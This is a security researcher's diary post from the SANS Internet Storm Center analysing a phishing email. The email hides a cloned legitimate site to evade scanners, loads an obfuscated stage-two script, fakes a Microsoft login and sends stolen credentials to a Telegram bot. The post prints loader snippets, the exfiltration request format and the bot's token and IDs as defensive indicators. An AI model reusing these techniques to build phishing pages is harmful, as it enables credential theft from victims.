---
title: Multiple Stages Phishing with Lure Stored in an HTML <div>, (Mon, Dec 14th)
url: https://isc.sans.edu/diary/rss/33622
source: SANS Internet Storm Center, InfoCON: green
date: 2026-12-14
fetch_date: 2026-12-15T21:04:58.986058
---

# Multiple Stages Phishing with Lure Stored in an HTML <div>, (Mon, Dec 14th)

# [Internet Storm Center](/)

[Sign In](/login.html)
[Sign Up](/register.html)

Handler on Duty: [Johannes Ullrich](/handler_list.html#johannes-ullrich "Johannes Ullrich")

Threat Level: [green](/infocon.html)

* [previous](/diary/33618)
* [next](/diary/33626)

Click [HERE](https://www.sans.org/profiles/xavier-mertens) to learn more about classes Xavier is teaching for SANS

# [Multiple Stages Phishing with Lure Stored in an HTML](/forums/diary/Multiple%2BStages%2BPhishing%2Bwith%2BLure%2BStored%2Bin%2Ban%2BHTML%2Bdiv/33622/)

**Published**: 2026-12-14. **Last Updated**: 2026-12-14 06:30:32 UTC
**by** [Xavier Mertens](/handler_list.html#xavier-mertens) (Version: 1)

[0 comment(s)](/diary/Multiple%2BStages%2BPhishing%2Bwith%2BLure%2BStored%2Bin%2Ban%2BHTML%2Bdiv/33622/#comments)

Here is an interesting phishing email that I received a couple of days ago. The mail was themed "December Salaris Bonus" with an attached HTML file that contained no malware binary but a nice credential stealin kit.

The HTML page contained a hidden clone of a legitimate Florida rental housing website (wildwoodlandingfl[.]com). It includes the site's own legitimate third-party embeds, menus, images, and the real phone number. None of this content is malicious. This entire clone sits inside a <div> that is never displayed:

```

<div class="MoEmId">
```

And the page's only <style> block is:

```

.MoEmId { display: none; }
```

This makes the lure site invisible to the victim. Cloning a benign, content rich legitimate page into a phishing document is a known technique to dilute keyword/heuristic scoring by phishing scanners and web reputation crawlers: automated analysis sees a legitimate business site, while the human never does.

The phishing kit is split in two stages.

Stage one (the loader) is hidden in an obfuscated Javascript that decodes an URL from Base64:

```

var app = '[email protected]';
window.msg = atob(OlEdIw+OlEdIwn+OlEdIwnn+OlEdIwnnn+OlEdIwnnnn+OlEdIwnnnnn+OlEdIwnnnnnn); document.write(window.msg);
...
<script src="&#x68;&#x74;&#x74;&#x70;&#x73;..."></script>
```

The stage 2 is loaded from this decoded URL:

```

hxxps://file-share-detail[.]web[.]app/bel.js
```

This bel.js file is also obfuscated (with obfuscator.io[[1](https://obfuscator.io)]) and overwrites the page with a classic fake "Email Security Login" mimicking the Microsoft's sign-in page.

Victims are geolocalized:

```

GET hxxp://ip-api[.]com/json/?fields=status,country,regionName,city,query
```

and credentials exfiltrated to a Telegram bot:

```

POST hxxps://api[.]telegram[.]org/bot<token>/sendMessage
text:"=== GENERAL ReZulT === Email ... Password ... IP ... User-Agent"
```

Note that the password is asked twice and sent two times to the Telegram bot! Bot details are:

```

Bot: @Bellybutton101bot (id 8028781265)
Chat: 8801595290 ("Bellybutton $$")
Token: 8028781265:AAG2xxU-DLNVDlFq4IPuHRXxjYk7OdZiupc
```

After a "successful" login, the victim is redirected to the page https://www.<victim-email-domain> and the "send\_result" success handler point to an "Adobe InDesign "Publish Online" document:

```

hxxps://indd[.]adobe[.]com/view/1d85d4b0-f212-4325-a4c1-0caf02a93ba2
```

Another funny anti-analysis trick: right click, F12 DevTools, and Ctrl+S/U/C/V/X/A/F/E and Ctrl+Shift+I/J are all disabled.

[1] <https://obfuscator.io>

Xavier Mertens (@xme)
Senior ISC Handler | SANS Principal Instructor | Freelance Consultant
[Xameco](https://xameco.be) | [PGP Key](https://xameco.be/pgpkey.txt)

Keywords: [Bot](/tag.html?tag=Bot) [DIV](/tag.html?tag=DIV) [Lure](/tag.html?tag=Lure) [Phishing](/tag.html?tag=Phishing) [Telegram](/tag.html?tag=Telegram)

[0 comment(s)](/diary/Multiple%2BStages%2BPhishing%2Bwith%2BLure%2BStored%2Bin%2Ban%2BHTML%2Bdiv/33622/#comments)

Click [HERE](https://www.sans.org/profiles/xavier-mertens) to learn more about classes Xavier is teaching for SANS

* [previous](/diary/33618)
* [next](/diary/33626)

### Comments

[Login here to join the discussion.](/login)

Top of page

×

![modal content]()

[Diary Archives](/diaryarchive.html)

* [![SANS.edu research journal](https://isc.sans.edu/images/researchjournal5.png)](/j/research)
* [Homepage](/index.html)
* [Diaries](/diaryarchive.html)
* [Podcasts](/podcast.html)
* [Jobs](/jobs)
* [Data](/data)
  + [TCP/UDP Port Activity](/data/port.html)
  + [Port Trends](/data/trends.html)
  + [SSH/Telnet Scanning Activity](/data/ssh.html)
  + [Weblogs](/weblogs)
  + [Domains](/data/domains.html)
  + [Threat Feeds Activity](/data/threatfeed.html)
  + [Threat Feeds Map](/data/threatmap.html)
  + [Useful InfoSec Links](/data/links.html)
  + [Presentations & Papers](/data/presentation.html)
  + [Research Papers](/data/researchpapers.html)
  + [API](/api)
* [Tools](/tools/)
  + [DShield Sensor](/howto.html)
  + [DNS Looking Glass](/tools/dnslookup)
  + [Honeypot (RPi/AWS)](/tools/honeypot)
  + [InfoSec Glossary](/tools/glossary)
* [Contact Us](/contact.html)
  + [Contact Us](/contact.html)
  + [About Us](/about.html)
  + [Handlers](/handler_list.html)* [About Us](/about.html)

[Slack Channel](/slack/index.html)

[Mastodon](https://infosec.exchange/%40sans_isc)

[Bluesky](https://bsky.app/profile/sansisc.bsky.social)

[X](https://twitter.com/sans_isc)

![](/adimg.html?id=)

© 2026 SANS™ Internet Storm Center
Developers: We have an [API](/api/) for you!   [![Creative Commons License](/images/cc.png)](https://creativecommons.org/licenses/by-nc-sa/4.0/)

* [Link To Us](/linkback.html)
* [About Us](/about.html)
* [Handlers](/handler_list.html)
* [Privacy Policy](/privacy.html)